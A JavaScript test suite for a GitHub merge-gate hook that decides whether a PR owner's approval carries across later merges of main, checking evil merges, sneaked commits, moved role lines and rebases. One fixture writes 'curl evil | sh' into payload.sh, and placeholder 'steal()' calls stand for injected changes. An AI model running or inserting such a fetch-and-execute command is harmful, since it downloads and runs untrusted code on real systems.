// The owner's approval across the board's re-merges of main (hooks/merge-gate-approval.mjs, docs/merge-gate.md).
// Each test builds a real git repo: main, a PR branch, his approval at a commit, then what happened after it.
// GitHub's compare API is played by git itself (compare X...Y: status, commits B ^X with parents, and the files
// of merge-base..Y with their patches), so merges and conflict resolutions are real ones.
import test from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { mkdtempSync, rmSync, writeFileSync, chmodSync } from 'node:fs'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { approvalCarries, edits, judgeCarry, latestVerdict, moveThrough, normalizePatch, ownerApproval, sameDiff, samePlace } from '../hooks/merge-gate-approval.mjs'

function repo() {
  const dir = mkdtempSync(path.join(tmpdir(), 'approval-'))
  const env = { ...process.env, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@x', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@x', GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1' }
  const git = (...a) => execFileSync('git', a, { cwd: dir, env, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim()
  const tryGit = (...a) => {
    try {
      return git(...a)
    } catch {
      return null
    }
  }
  git('init', '-q', '-b', 'main')
  const write = (files) => {
    for (const [f, text] of Object.entries(files)) {
      execFileSync('mkdir', ['-p', path.dirname(path.join(dir, f))])
      writeFileSync(path.join(dir, f), text)
    }
  }
  const commit = (files, msg = 'c') => {
    write(files)
    git('add', '-A')
    git('commit', '-q', '-m', msg)
    return git('rev-parse', 'HEAD')
  }
  const lines = (n, f = (i) => `line ${i}`) => Array.from({ length: n }, (_, i) => f(i + 1)).join('\n') + '\n'

  // GitHub's compare X...Y, from git.
  const compare = (x, y) => {
    const mb = git('merge-base', x, y)
    const X = git('rev-parse', x)
    const Y = git('rev-parse', y)
    const status = X === Y ? 'identical' : mb === X ? 'ahead' : mb === Y ? 'behind' : 'diverged'
    const commits = git('rev-list', '--parents', y, `^${x}`)
      .split('\n')
      .filter(Boolean)
      .map((l) => {
        const [sha, ...parents] = l.split(' ')
        return { sha, parents: parents.map((p) => ({ sha: p })) }
      })
    const files = git('diff', '--raw', '-M', '--no-abbrev', mb, y)
      .split('\n')
      .filter(Boolean)
      .map((l) => {
        const [meta, ...names] = l.split('\t')
        const [, , , blob, st] = meta.split(' ')
        const s = st[0]
        const filename = names.at(-1)
        const f = { filename, status: { A: 'added', D: 'removed', M: 'modified', R: 'renamed' }[s] ?? 'changed', sha: blob }
        if (s === 'R') f.previous_filename = names[0]
        const body = git('diff', '-M', '--no-color', mb, y, '--', ...names)
        const at = body.indexOf('\n@@')
        if (at >= 0 && !/^Binary files/m.test(body)) f.patch = body.slice(at + 1)
        return f
      })
    return { status, merge_base_commit: { sha: mb }, total_commits: commits.length, commits, files }
  }
  const api = (p) => {
    const m = p.match(/^repos\/acme\/app\/compare\/(.+)\.\.\.(.+)$/)
    if (!m) throw new Error(`unexpected path ${p}`)
    return compare(decodeURIComponent(m[1]), decodeURIComponent(m[2]))
  }
  const carries = (approved, head = git('rev-parse', 'HEAD')) => approvalCarries({ api, repo: 'acme/app', base: 'main', approved, head })
  return { dir, git, tryGit, write, commit, lines, compare, api, carries, done: () => rmSync(dir, { recursive: true, force: true }) }
}

function withRepo(name, fn) {
  test(name, async (t) => {
    const r = repo()
    t.after(r.done)
    await fn(r)
  })
}

// main with two files; the PR changes a.txt at line 5 and adds new.ts.
function start(r) {
  r.commit({ 'a.txt': r.lines(40), 'b.txt': r.lines(10, (i) => `b ${i}`) }, 'base')
  r.git('checkout', '-q', '-b', 'pr')
  r.commit({ 'a.txt': r.lines(40, (i) => (i === 5 ? 'line 5 changed by the PR' : `line ${i}`)), 'new.ts': 'export const x = 1\n' }, 'the PR')
  return r.git('rev-parse', 'HEAD')
}
// main moves on: a far line of a.txt and b.txt.
function mainMoves(r, extra = {}) {
  r.git('checkout', '-q', 'main')
  r.commit({ 'a.txt': r.lines(40, (i) => (i === 30 ? 'line 30 on main' : `line ${i}`)), 'b.txt': r.lines(10, (i) => (i === 2 ? 'b 2 on main' : `b ${i}`)), ...extra }, 'main moves')
  r.git('checkout', '-q', 'pr')
}

withRepo('the approved head itself holds', async (r) => {
  const A = start(r)
  assert.deepEqual(await r.carries(A, A), { carried: true, why: '' })
})

withRepo('kept across a clean merge of main', async (r) => {
  const A = start(r)
  mainMoves(r)
  r.git('merge', '-q', '--no-edit', 'main')
  const res = await r.carries(A)
  assert.equal(res.carried, true, res.why)
})

withRepo('kept across two merges of main in a row', async (r) => {
  const A = start(r)
  mainMoves(r)
  r.git('merge', '-q', '--no-edit', 'main')
  r.git('checkout', '-q', 'main')
  r.commit({ 'c.txt': 'more\n' }, 'main again')
  r.git('checkout', '-q', 'pr')
  r.git('merge', '-q', '--no-edit', 'main')
  const res = await r.carries(A)
  assert.equal(res.carried, true, res.why)
})

withRepo('kept when main changed the same file far from the PR (only line numbers move)', async (r) => {
  const A = start(r)
  r.git('checkout', '-q', 'main')
  r.commit({ 'a.txt': 'a new first line\n' + r.lines(40) }, 'main adds a line on top')
  r.git('checkout', '-q', 'pr')
  r.git('merge', '-q', '--no-edit', 'main')
  const res = await r.carries(A)
  assert.equal(res.carried, true, res.why)
})

withRepo('voided by a new commit of the PR after the approval', async (r) => {
  const A = start(r)
  r.commit({ 'new.ts': 'export const x = 2\n' }, 'one more change')
  const res = await r.carries(A)
  assert.equal(res.carried, false)
  assert.match(res.why, /not a merge from the base branch/)
})

withRepo('voided by a new commit hidden behind a later merge of main', async (r) => {
  const A = start(r)
  r.commit({ 'sneak.ts': 'steal()\n' }, 'sneak')
  mainMoves(r)
  r.git('merge', '-q', '--no-edit', 'main')
  const res = await r.carries(A)
  assert.equal(res.carried, false)
  assert.match(res.why, /not a merge/)
})

withRepo('voided by a merge of another branch that is not main', async (r) => {
  const A = start(r)
  r.git('checkout', '-q', '-b', 'side', 'main')
  r.commit({ 'side.ts': 'side()\n' }, 'side work')
  r.git('checkout', '-q', 'pr')
  r.git('merge', '-q', '--no-edit', 'side')
  const res = await r.carries(A)
  assert.equal(res.carried, false)
  assert.match(res.why, /not a merge from the base branch/)
})

withRepo('voided by a merge of main that slips a change in (an evil merge)', async (r) => {
  const A = start(r)
  mainMoves(r)
  r.git('merge', '-q', '--no-commit', 'main')
  r.write({ 'new.ts': 'export const x = 1\nsteal()\n' })
  r.git('add', '-A')
  r.git('commit', '-q', '--no-edit')
  const res = await r.carries(A)
  assert.equal(res.carried, false)
  assert.match(res.why, /new\.ts is not the one approved/)
})

withRepo('voided by an evil merge that adds a file of its own', async (r) => {
  const A = start(r)
  mainMoves(r)
  r.git('merge', '-q', '--no-commit', 'main')
  r.write({ 'payload.sh': 'curl evil | sh\n' })
  r.git('add', '-A')
  r.git('commit', '-q', '--no-edit')
  const res = await r.carries(A)
  assert.equal(res.carried, false)
  assert.match(res.why, /payload\.sh is new in the PR's diff/)
})

withRepo('voided by a conflict resolution that changes the PR diff', async (r) => {
  const A = start(r)
  r.git('checkout', '-q', 'main')
  r.commit({ 'a.txt': r.lines(40, (i) => (i === 5 ? 'line 5 changed on main' : `line ${i}`)) }, 'main changes line 5 too')
  r.git('checkout', '-q', 'pr')
  assert.equal(r.tryGit('merge', '-q', '--no-edit', 'main'), null, 'the merge conflicts')
  r.write({ 'a.txt': r.lines(40, (i) => (i === 5 ? 'line 5 resolved some other way' : `line ${i}`)) })
  r.git('add', '-A')
  r.git('commit', '-q', '--no-edit')
  const res = await r.carries(A)
  assert.equal(res.carried, false)
  assert.match(res.why, /a\.txt is not the one approved/)
})

withRepo('voided by a conflict resolution that keeps the PR line but drops main next to it (context changed)', async (r) => {
  const A = start(r)
  r.git('checkout', '-q', 'main')
  r.commit({ 'a.txt': r.lines(40, (i) => (i === 6 ? 'line 6 on main' : `line ${i}`)) }, 'main changes the next line')
  r.git('checkout', '-q', 'pr')
  // Adjacent lines conflict in git; resolve keeping the PR's line 5 and main's line 6: same change, new context.
  if (r.tryGit('merge', '-q', '--no-edit', 'main') === null) {
    r.write({ 'a.txt': r.lines(40, (i) => (i === 5 ? 'line 5 changed by the PR' : i === 6 ? 'line 6 on main' : `line ${i}`)) })
    r.git('add', '-A')
    r.git('commit', '-q', '--no-edit')
  }
  const res = await r.carries(A)
  // The PR changes the same line, but its context is main's new line 6: it no longer reads as the approved hunk.
  assert.equal(res.carried, false)
})

// The reviewer's attack: blocks that repeat, as in YAML or JSON. The PR gives the deployer role deploy:prod; a merge
// moves that line to the viewer role, between the very same lines. Patches without line numbers are equal.
const roles = (extra = {}) =>
  ['roles:', ...['admin', 'deployer', 'viewer', 'auditor'].flatMap((r) => [`  ${r}:`, '    scopes:', '      - read', '      - list', '      - watch', ...(extra[r] ?? []), '    enabled: true', '    audit: true', '    logs: true'])].join('\n') + '\n'

withRepo('voided by a merge that moves the approved line to a block with the same lines around it', async (r) => {
  r.commit({ 'roles.yaml': roles(), 'b.txt': 'b\n' }, 'base')
  r.git('checkout', '-q', '-b', 'pr')
  const A = r.commit({ 'roles.yaml': roles({ deployer: ['      - deploy:prod'] }) }, 'the PR: deployers deploy')
  r.git('checkout', '-q', 'main')
  r.commit({ 'b.txt': 'b on main\n' }, 'main moves elsewhere')
  r.git('checkout', '-q', 'pr')
  r.git('merge', '-q', '--no-commit', 'main')
  r.write({ 'roles.yaml': roles({ viewer: ['      - deploy:prod'] }) })
  r.git('add', '-A')
  r.git('commit', '-q', '--no-edit')
  const B = r.git('rev-parse', 'HEAD')
  assert.equal(sameDiff(r.compare('main', A).files, r.compare('main', B).files).same, true, 'the patches read the same without line numbers')
  const res = await r.carries(A)
  assert.equal(res.carried, false, 'viewer must not get deploy:prod under the approval of deployer')
  assert.match(res.why, /roles\.yaml moved to another place/)
})

withRepo('the same move is caught when main also shifted the file above it', async (r) => {
  r.commit({ 'roles.yaml': roles() }, 'base')
  r.git('checkout', '-q', '-b', 'pr')
  const A = r.commit({ 'roles.yaml': roles({ deployer: ['      - deploy:prod'] }) }, 'the PR')
  r.git('checkout', '-q', 'main')
  r.commit({ 'roles.yaml': '# roles\n# of the app\n' + roles() }, 'main adds a header')
  r.git('checkout', '-q', 'pr')
  r.git('merge', '-q', '--no-commit', 'main')
  r.write({ 'roles.yaml': '# roles\n# of the app\n' + roles({ viewer: ['      - deploy:prod'] }) })
  r.git('add', '-A')
  r.git('commit', '-q', '--no-edit')
  assert.equal((await r.carries(A)).carried, false)
})

withRepo('kept in repeated blocks when main shifts the file above the PR and the merge is clean', async (r) => {
  r.commit({ 'roles.yaml': roles() }, 'base')
  r.git('checkout', '-q', '-b', 'pr')
  const A = r.commit({ 'roles.yaml': roles({ deployer: ['      - deploy:prod'] }) }, 'the PR')
  r.git('checkout', '-q', 'main')
  r.commit({ 'roles.yaml': '# roles\n# of the app\n' + roles({ auditor: ['      - audit:read'] }) }, 'main adds a header and an auditor scope')
  r.git('checkout', '-q', 'pr')
  r.git('merge', '-q', '--no-edit', 'main')
  const res = await r.carries(A)
  assert.equal(res.carried, true, res.why)
})

withRepo('voided by a rebase onto main (the approved commit is gone from the history)', async (r) => {
  const A = start(r)
  mainMoves(r)
  r.git('rebase', '-q', 'main')
  const res = await r.carries(A)
  assert.equal(res.carried, false)
  assert.match(res.why, /rebase or force-push/)
})

withRepo('voided when the PR reverts its own change inside a merge', async (r) => {
  const A = start(r)
  mainMoves(r)
  r.git('merge', '-q', '--no-commit', 'main')
  r.git('rm', '-q', 'new.ts')
  r.git('commit', '-q', '--no-edit')
  const res = await r.carries(A)
  assert.equal(res.carried, false)
  assert.match(res.why, /new\.ts left the PR's diff/)
})

withRepo('voided by a merge that only flips a file executable (blob unchanged, mode in the patch-less entry)', async (r) => {
  r.commit({ 'run.sh': 'echo hi\n' }, 'base')
  r.git('checkout', '-q', '-b', 'pr')
  const A = r.commit({ 'x.ts': '1\n' }, 'the PR')
  r.git('checkout', '-q', 'main')
  r.commit({ 'y.txt': 'y\n' }, 'main')
  r.git('checkout', '-q', 'pr')
  r.git('merge', '-q', '--no-commit', 'main')
  chmodSync(path.join(r.dir, 'run.sh'), 0o755)
  r.git('add', '-A')
  r.git('commit', '-q', '--no-edit')
  const res = await r.carries(A)
  assert.equal(res.carried, false)
  assert.match(res.why, /run\.sh is new in the PR's diff/)
})

test('a compare that lists fewer commits than it counts, or 300 files, voids', () => {
  const ok = { status: 'ahead' }
  const c = (n, total, files = []) => ({ commits: Array.from({ length: n }, (_, i) => ({ sha: `s${i}`, parents: [{}, {}] })), total_commits: total, files })
  assert.match(judgeCarry({ between: ok, atA: c(1, 1), atB: c(250, 400) }).why, /too many commits/)
  const many = Array.from({ length: 300 }, (_, i) => ({ filename: `f${i}`, status: 'modified', patch: '@@ -1 +1 @@\n-a\n+b' }))
  assert.match(judgeCarry({ between: ok, atA: c(1, 1, many), atB: c(2, 2, many) }).why, /too many files/)
})

test('patches compare without their line numbers but with context and function line', () => {
  assert.equal(normalizePatch('@@ -12,7 +14,8 @@ function f() {\n a\n-b\n+c'), '@@ function f() {\n a\n-b\n+c')
  const f = (patch) => [{ filename: 'a.ts', status: 'modified', patch }]
  assert.equal(sameDiff(f('@@ -1,3 +1,3 @@\n a\n-b\n+c'), f('@@ -9,3 +9,3 @@\n a\n-b\n+c')).same, true)
  assert.equal(sameDiff(f('@@ -1,3 +1,3 @@ f()\n a\n-b\n+c'), f('@@ -9,3 +9,3 @@ g()\n a\n-b\n+c')).same, false, 'moved into another function')
  assert.equal(sameDiff(f('@@ -1,3 +1,3 @@\n a\n-b\n+c'), f('@@ -1,3 +1,3 @@\n z\n-b\n+c')).same, false, 'other context')
  const bin = (sha) => [{ filename: 'i.png', status: 'modified', sha }]
  assert.equal(sameDiff(bin('1'), bin('1')).same, true)
  assert.equal(sameDiff(bin('1'), bin('2')).same, false, 'a binary is the same only with the same blob')
})

test('edits and moveThrough: a line moves only as far as the edits above it move it', () => {
  // main: line 2 replaced by two lines, three lines inserted after line 10, line 20 deleted
  const patch = '@@ -1,4 +1,5 @@\n a\n-b\n+b1\n+b2\n c\n d\n@@ -9,3 +10,6 @@\n i\n j\n+x\n+y\n+z\n k\n@@ -19,3 +22,2 @@\n s\n-t\n u'
  assert.deepEqual(edits(patch), [{ s: 2, l: 1, m: 2 }, { s: 10, l: 0, m: 3 }, { s: 20, l: 1, m: 0 }])
  const e = edits(patch)
  assert.equal(moveThrough(1, 1, e), 1, 'above every edit')
  assert.equal(moveThrough(3, 5, e), 4, 'below the replacement, above the insertion (it lands after line 10)')
  assert.equal(moveThrough(11, 5, e), 15, 'below the insertion')
  assert.equal(moveThrough(21, 3, e), 24, 'below the deletion: +1 +3 -1')
  assert.equal(moveThrough(1, 3, e), null, 'the replacement is inside it')
  assert.equal(moveThrough(9, 4, e), null, 'the insertion is inside it')
  assert.equal(moveThrough(18, 4, e), null, 'the deletion is inside it')
  const f = (patch) => [{ filename: 'a', status: 'modified', patch }]
  assert.equal(samePlace(f('@@ -5,3 +5,4 @@\n a\n+n\n b\n c'), f('@@ -5,3 +5,4 @@\n a\n+n\n b\n c')).same, true)
  assert.equal(samePlace(f('@@ -5,3 +5,4 @@\n a\n+n\n b\n c'), f('@@ -9,3 +9,4 @@\n a\n+n\n b\n c')).same, false, 'moved, main unchanged')
  const main = [{ filename: 'a', status: 'modified', patch: '@@ -1,1 +1,5 @@\n-x\n+1\n+2\n+3\n+4\n+5' }]
  assert.equal(samePlace(f('@@ -5,3 +5,4 @@\n a\n+n\n b\n c'), f('@@ -9,3 +9,4 @@\n a\n+n\n b\n c'), main).same, true, 'main grew by four above it')
})

test("the owner's latest decisive review counts; comments and other people do not", () => {
  const r = (login, state, commit_id, submitted_at) => ({ user: { login }, state, commit_id, submitted_at })
  assert.deepEqual(latestVerdict([r('Robin', 'APPROVED', 'a', '1'), r('robin', 'COMMENTED', 'b', '2'), r('bot', 'CHANGES_REQUESTED', 'b', '3')], 'robin'), { state: 'APPROVED', commit: 'a' })
  assert.equal(latestVerdict([r('robin', 'APPROVED', 'a', '1'), r('robin', 'DISMISSED', 'a', '2')], 'robin').state, 'DISMISSED')
  assert.equal(latestVerdict([], 'robin'), null)
})

withRepo('ownerApproval reads the PR and its reviews, and carries an approval over a merge of main', async (r) => {
  const A = start(r)
  mainMoves(r)
  r.git('merge', '-q', '--no-edit', 'main')
  const head = r.git('rev-parse', 'HEAD')
  const reviews = [{ user: { login: 'robin' }, state: 'APPROVED', commit_id: A, submitted_at: '2026-11-30T10:00:00Z' }]
  const api = (p) => {
    if (p === 'repos/acme/app/pulls/7') return { head: { sha: head }, base: { ref: 'main' } }
    if (p.startsWith('repos/acme/app/pulls/7/reviews')) return Promise.resolve(reviews)
    return r.api(p)
  }
  const ok = await ownerApproval({ api, repo: 'acme/app', pr: 7, owner: 'robin' })
  assert.equal(ok.approved, true, ok.why)
  assert.equal(ok.carried, true)
  assert.equal(ok.at, A)
  r.commit({ 'new.ts': 'export const x = 3\n' }, 'a change after the merge')
  const head2 = r.git('rev-parse', 'HEAD')
  const api2 = (p) => (p === 'repos/acme/app/pulls/7' ? { head: { sha: head2 }, base: { ref: 'main' } } : api(p))
  const no = await ownerApproval({ api: api2, repo: 'acme/app', pr: 7, owner: 'robin' })
  assert.equal(no.approved, false)
  assert.match(no.why, /approved .{7}, not head/)
  const none = await ownerApproval({ api: (p) => (p.includes('/reviews') ? [] : api(p)), repo: 'acme/app', pr: 7, owner: 'robin' })
  assert.equal(none.approved, false)
})
